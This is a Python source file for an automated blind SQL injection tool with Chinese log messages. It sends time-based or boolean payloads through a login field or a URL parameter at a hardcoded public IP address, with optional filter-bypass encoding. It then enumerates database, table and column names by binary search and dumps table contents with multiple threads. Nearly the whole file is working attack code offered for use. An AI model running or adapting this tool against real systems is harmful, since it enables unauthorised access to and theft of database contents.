import time
import requests
import logging
from urllib.parse import quote
from concurrent.futures import ThreadPoolExecutor, as_completed
import pandas
import yaml
import bypass

RED = '\033[31m'
RESET = '\033[0m'
logging.basicConfig(
    level=logging.INFO,
    format='%(message)s',
    handlers=[
        logging.StreamHandler()
    ]
)

with open("template.yaml",mode='r',encoding='utf-8') as f:
    TEMPLATE=yaml.safe_load(f)
    
class SQLinjector:
    def __init__(self):
        
        self.url = "http://47.109.133.1/sql/sql.php"
        self.method = 'post'
        self.dbms='mysql'
        
        self.bypass=False  

        #时间盲注配置
        self.time_based = True
        self.delay = 1
        self.sleep = 1
        
        #布尔盲注的成功标识
        self.success_indicator = 'successful'

        self.max_workers = 10
        self.max_tries = 3
        self.time_out = 5
        self.info = {
            "db_len": '',
            "db_name": '',
            "tb_len": '',
            "tb_name": '',
            "col_len": '',
            "col_name": '',
            "data_len": ''
        }
        self.executor = ThreadPoolExecutor(self.max_workers)
        self.session = requests.Session()
        self.template= TEMPLATE[self.dbms]['blind']
        self.comment =  self.template['comment']
   
    def sent_request(self, payload):
        payload=bypass.bypass(payload) if self.bypass else payload
        headers = {
            "Connection": "keep-alive",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36 Edg/142.0.0.0"
        }
        for i in range(self.max_tries):
            try:
                response = None
                if self.method == 'get':
                    exe_url = self.url + quote("1' and " + payload)
                    req_kwargs = {'url': exe_url, 'headers': headers, 'timeout': self.time_out}
                elif self.method == 'post':
                    data = {
                        "username": f"1' or {payload}"
                    }
                    req_kwargs = {'url': self.url, 'data': data, 'headers': headers, 'timeout': self.time_out}

                if self.time_based:
                    t1 = time.time()
                    response = self.session.get(**req_kwargs) if self.method == 'get' else self.session.post(** req_kwargs)
                    t2 = time.time()
                else:
                    response = self.session.get(**req_kwargs) if self.method == 'get' else self.session.post(** req_kwargs)

                if response.status_code != 200:
                    logging.error(f"{RED}❗响应码{response.status_code}{RESET}")
                    return False

                if self.time_based:
                    return (t2 - t1) > self.delay
                else:
                    return self.success_indicator in response.text

            except Exception as e:
                logging.error(f"{RED}❗{i+1}/{self.max_tries}请求失败: {e}{RESET}")

    def binary_search(self, template, left, right):
        while left < right:
            mid = (left + right) // 2
            if_gt = self.template['if_gt'].format(template=template, mid=mid, sleep=self.template['sleep_func'].format(sec=self.sleep))
            if self.time_based:
                payload = f"{if_gt}{self.comment}"
            else:
                payload = f"({template}>{mid}){self.comment}"
            if self.sent_request(payload):
                left = mid + 1
            else:
                right = mid

        if_eq = self.template['if_eq'].format(template=template, val=left, sleep=self.template['sleep_func'].format(sec=self.sleep))
        if self.time_based:
            payload = f"{if_eq}{self.comment}"
        else:
            payload = f"({template}={left}){self.comment}"

        if self.sent_request(payload):
            return left
        else:
            return -1

    def get_char(self, template, left=32, right=126):
        mid = self.binary_search(template, left, right)
        if mid != -1:
            logging.info(f"[+]获得字符: {chr(mid)}")
            return chr(mid)
        else:
            return ' '

    def get_len(self, template, left=0, right=20):
        mid = self.binary_search(template, left, right)
        if mid != -1:
            return mid
        else:
            return -1

    def get_database_len(self):
        logging.info("正在获取数据库名长度")
        template = self.template['db_len']
        len = self.get_len(template, 1, 100)
        if len != -1:
            self.info['db_len'] = len
            logging.info(f"[+]获得当前数据库名长度: {str(len)}")
            return len
        else:
            logging.error(f"{RED}❗获取数据库长度失败{RESET}")
            self.get_info()

    def get_database_name(self, db_len=0):
        db_len = db_len or self.get_database_len()
        db_name = [""] * db_len

        def worker(pos):
            template=self.template['db_name'].format(pos=pos)
            char = self.get_char(template)
            return char

        futures = {self.executor.submit(worker, pos): pos for pos in range(1, db_len + 1)}

        for future in as_completed(futures):
            pos = futures[future]
            try:
                result = future.result()
                db_name[pos - 1] = result
            except Exception as e:
                logging.error(f"{RED}❗线程{pos}: 获取数据库名失败:{e}{RESET}")

        db_name = "".join(db_name)
        logging.info(f"[+]获得数据库名字: {db_name}")
        self.info["db_name"] = db_name
        return db_name.split(",")

    def get_table_num(self, db_name):
        logging.info("开始获取表的数量")
        template = self.template['tb_num'].format(db_name=db_name)
        len = self.get_len(template)
        if len != -1:
            logging.info(f"[+]获得{db_name}所有表的数量: {str(len)}")
            return len
        else:
            logging.error(f"{RED}❗获取{db_name}表数量失败{RESET}")
            self.get_info()

    def get_table_len(self, db_name, tb_num):
        tb_len = [""] * tb_num

        def worker(n):
            logging.info(f"正在获取第{n+1}张表的长度")
            template = self.template['tb_len'].format(db_name=db_name,n=n)
            len = self.get_len(template)
            return n, len

        futures = {self.executor.submit(worker, n): n for n in range(tb_num)}
        for future in as_completed(futures):
            n = futures[future]
            try:
                result = future.result()
                tb_len[n] = result[1]
            except Exception as e:
                logging.error(f"{RED}❗获取第{n+1}张表的长度失败:{e}{RESET}")
                self.get_info()

        self.info["tb_len"] = tb_len
        return tb_len

    def get_table_name(self, db_name, tb_num=0, tb_len=0):
        tb_num = tb_num or self.get_table_num(db_name)
        tb_len = tb_len or self.get_table_len(db_name, tb_num)
        tb_names = [""] * tb_num
        Futures = [""] * tb_num

        def worker(n, pos):
            template = self.template['tb_name'].format(db_name=db_name,n=n,pos=pos)
            logging.info(f"正在获取第{n+1}张表的第{pos}个字符")
            char = self.get_char(template)
            return (pos, char)

        for n in range(tb_num):
            Futures[n] = {self.executor.submit(worker, n, pos): pos for pos in range(1, tb_len[n] + 1)}

        for n in range(tb_num):
            tb_name = [""] * tb_len[n]
            for future in as_completed(Futures[n]):
                pos = Futures[n][future]
                try:
                    result = future.result()
                    tb_name[pos - 1] = result[1]
                except Exception as e:
                    logging.error(f"{RED}❗线程{n+1}-{pos}失败:{e}{RESET}")

            tb_names[n] = ''.join(tb_name)
            logging.info(f"[+]获得表{n+1}的名字 {tb_names[n]}")

        logging.info(f"[+]各表的名字:\n {tb_names}")
        self.info["tb_name"] = tb_names
        return tb_names

    def get_column_num(self, db_name, tb_name):
        logging.info(f"正在获取表{tb_name}的列数")
        template = self.template['col_num'].format(db_name=db_name,tb_name=tb_name)
        col_num = self.get_len(template)
        logging.info(f"[+]表{tb_name}的列数: {col_num}")
        return col_num

    def get_column_len(self, db_name, tb_name, col_num):
        col_len = [""] * col_num

        def worker(n):
            logging.info(f"正在获得表{tb_name}的第{n+1}个字段的长度")
            template = self.template['col_len'].format(db_name=db_name,tb_name=tb_name,n=n)
            len = self.get_len(template)
            return n, len

        futures = {self.executor.submit(worker, n): n for n in range(col_num)}
        for future in as_completed(futures):
            n = futures[future]
            try:
                result = future.result()
                col_len[n] = result[1]
            except Exception as e:
                logging.error(f"{RED}❗线程{n+1}失败: {e}{RESET}")
                col_len[n] = -1

        logging.info(f"[+]字段长度: {col_len}")
        self.info["col_len"] = col_len
        return col_len

    def get_column_name(self, db_name, tb_name, col_num=0, col_len=0):
        col_num = col_num or self.get_column_num(db_name, tb_name)
        col_len = col_len or self.get_column_len(db_name, tb_name, col_num)

        column_names = [""] * col_num
        Futures = [""] * col_num

        def worker(n, pos):
            logging.info(f"正在获得表{tb_name}的第{n+1}个字段名的第{pos}个字符")
            template = self.template['col_name'].format(pos=pos,db_name=db_name,tb_name=tb_name,n=n)
            char = self.get_char(template)
            return (n, pos, char)

        for n in range(col_num):
            Futures[n] = {self.executor.submit(worker, n, pos): (n, pos) for pos in range(1, col_len[n] + 1)}

        for n in range(col_num):
            col_name = [""] * col_len[n]
            for future in as_completed(Futures[n]):
                n, pos = Futures[n][future]
                try:
                    result = future.result()
                    col_name[pos - 1] = result[2]
                except Exception as e:
                    logging.error(f"{RED}❗线程{n+1}-{pos}失败: {e}{RESET}")
            column_names[n] = ''.join(col_name)

        logging.info(f"[+]各字段名: {column_names}")
        self.info["col_name"] = column_names
        return column_names

    def get_column_data_len(self, tb_name, col_name):
        data_len = {}

        def worker(column):
            logging.info(f"正在获取列{column}的数据长度")
            template = self.template['data_len'].format(column=column,tb_name=tb_name)
            data_len = self.get_len(template, 0, 200)
            if data_len == -1:
                logging.error(f"{RED}❗获取数据长度失败{RESET}")
            return data_len

        futures = {self.executor.submit(worker, column): column for column in col_name}
        for future in as_completed(futures):
            column = futures[future]
            try:
                result = future.result()
                data_len[column] = result
            except Exception as e:
                logging.error(f"{RED}❗获取列{column}的数据长度失败: {e}{RESET}")

        self.info["data_len"] = data_len
        return data_len

    def get_table_data(self, tb_name, col_name, data_len=0):
        data_len = data_len or self.get_column_data_len(tb_name, col_name)
        column_data = {}
        Futures = []

        def worker(pos, column):
            logging.info(f"正在获取列{column}数据的第{pos}个字符")
            template = self.template['col_data'].format(column=column,pos=pos,tb_name=tb_name)
            char = self.get_char(template)
            return char

        for column, len_val in data_len.items():
            Futures.append({self.executor.submit(worker, pos, column): (column, pos) for pos in range(1, len_val + 1)})
            column_data[column] = [""] * len_val

        for futures in Futures:
            for future in as_completed(futures):
                column, pos = futures[future]
                try:
                    result = future.result()
                    column_data[column][pos - 1] = result
                except Exception as e:
                    logging.error(f"{RED}❗获取列{column}的数据失败: {e}{RESET}")

        for column in column_data:
            column_data[column] = ''.join(column_data[column]).split(',')

        try:
            table_data = pandas.DataFrame(column_data)
        except Exception as e:
            logging.error(f"{RED}❗{e}{RESET}")
            logging.info(f"[+]获得表{tb_name}的列数据{column_data}")
        logging.info(f"\n[+]获得表{tb_name}的数据:\n {table_data}\n")
        
    def get_info(self):
        logging.info("[+]数据库信息:")
        for key, value in self.info.items():
            logging.info(f"{key}: {value}")
        exit()

    def run(self):
        # 获取数据库名
        db_names = self.get_database_name()
        for i in range(len(db_names)):
            logging.info(f"{i+1}.{db_names[i]}")
        opt = int(input("选择数据库(选 0退出):\n"))
        if opt == 0:
            self.get_info()
        db_name = db_names[opt - 1]

        # 获取表信息
        tb_names = self.get_table_name(db_name)
        for t in tb_names:
            for i in range(len(tb_names)):
                logging.info(f"{i+1}.{tb_names[i]}")
            opt = int(input("选择需要爆破的表(选 0退出):\n"))
            if opt == 0:
                self.get_info()

            tb_name = tb_names[opt - 1]

            # 获取字段名
            col_name = self.get_column_name(db_name, tb_name)

            # 获取表格数据
            confirm = input("还要继续进行注入吗?1.是 0.否\n选择: ")
            if confirm != '0':
                self.get_table_data(tb_name, col_name)
            else:
                self.get_info()

        self.get_info()

if __name__ == "__main__":
    injector = SQLinjector()
    injector.run()
    # injector.sent_request()
